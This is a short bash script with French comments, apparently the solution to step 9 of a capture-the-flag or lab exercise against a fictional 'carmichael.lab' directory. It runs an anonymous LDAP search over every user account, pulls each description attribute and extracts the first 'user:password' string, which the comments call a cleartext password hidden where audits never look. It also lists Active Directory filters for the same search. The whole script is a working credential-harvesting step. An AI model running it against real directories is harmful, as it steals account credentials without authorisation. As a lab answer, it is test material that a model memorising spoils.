#!/bin/bash
# Tache 9 : un mot de passe est planque en clair dans l'attribut "description"
# d'un compte (champ libre que les audits n'inspectent jamais). On lit la
# description de TOUS les users, et on extrait le jeton de forme "user:password".
LDAP="ldap://directory.carmichael.lab"
BASE="DC=carmichael,DC=local"   # acces annuaire issu de la tache 8

# Enumeration de TOUS les comptes selon le type d'annuaire :
#   - Active Directory : filtre (objectClass=user) ou (objectCategory=person),
#     identifiant de connexion = sAMAccountName.
#   - Ici (OpenLDAP) : filtre (objectClass=inetOrgPerson), identifiant = uid.

ldapsearch -x -H "$LDAP" -b "$BASE" "(objectClass=inetOrgPerson)" description 2>/dev/null \
  | grep '^description:' \
  | grep -oE '[A-Za-z0-9_.-]+:[^ ]+' \
  | head -n 1
